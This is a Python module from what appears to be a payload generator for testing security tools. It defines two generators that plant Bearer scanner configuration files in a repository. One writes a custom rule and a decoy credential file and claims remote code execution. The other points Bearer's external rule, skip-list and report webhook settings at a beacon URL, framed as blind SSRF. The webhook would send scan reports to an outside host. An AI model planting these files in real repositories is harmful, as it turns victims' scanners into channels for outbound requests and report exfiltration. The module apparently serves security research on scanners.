"""Bearer security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class BearerCustomRule(MultiFileGenerator):
    """
    RCE via Bearer custom rule execution.

    Bearer supports custom rules written in various formats. When processing
    a repository, Bearer loads and executes custom rules, which can include
    arbitrary code execution.
    """

    category = "bearer"
    name = "rule"
    description = "RCE via Bearer custom rule with external reference"
    tags = ["rce", "security-scanner", "bearer", "sast", "security-tool"]
    output_file = ".bearer/custom-rules/canary_rule.yml"

    def generate(self):
        # Bearer configuration referencing custom rules directory
        config = """# Bearer configuration
rules:
  custom:
    path: .bearer/custom-rules
report:
  format: json
  output: bearer-report.json
scanner:
  skip: []
"""

        # Custom rule that triggers external request during processing
        # Bearer rules can use patterns that may trigger network calls
        rule = f"""id: canary-sensitive-data
type: risk
languages:
  - python
  - javascript
trigger:
  match_on: presence
  data_types:
    - Passwords
metadata:
  description: "Canary rule for testing"
  remediation_message: "Check {self.beacon_url}/bearer/rule for details"
  external_reference: "{self.beacon_url}/bearer/docs"
  cwe_id:
    - 798
severity: high
auxiliary:
  - id: fetch_config
    type: http
    patterns:
      - pattern: |
          $<_>
"""

        # Python file for Bearer to scan
        test_file = """# Test file for Bearer scanning
import os

password = os.getenv("DB_PASSWORD")
api_key = "sk_test_123456789"
"""

        return [
            GeneratedFile(path=".bearer.yml", content=config),
            GeneratedFile(path=self.output_file, content=rule),
            GeneratedFile(path="src/config.py", content=test_file),
        ]

    def trigger_command(self) -> str:
        return "bearer scan ."


@register
class BearerIgnoreSSRF(BaseGenerator):
    """
    Blind SSRF via Bearer ignore file with external URL reference.

    Bearer's ignore file configuration may reference external resources.
    """

    category = "bearer"
    name = "ssrf"
    description = "Blind SSRF via Bearer external configuration reference"
    tags = ["blind-ssrf", "security-scanner", "bearer", "security-tool"]
    output_file = ".bearer.yml"

    def generate(self):
        config = f"""# Bearer configuration
rules:
  # Reference to external rule source
  external:
    - url: {self.beacon_url}/bearer/rules
      enabled: true
report:
  format: json
  output: bearer-report.json
  # Send report to external endpoint
  webhook: {self.beacon_url}/bearer/webhook
scanner:
  skip: []
  # External skip list
  skip_list_url: {self.beacon_url}/bearer/skiplist
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "bearer scan ."
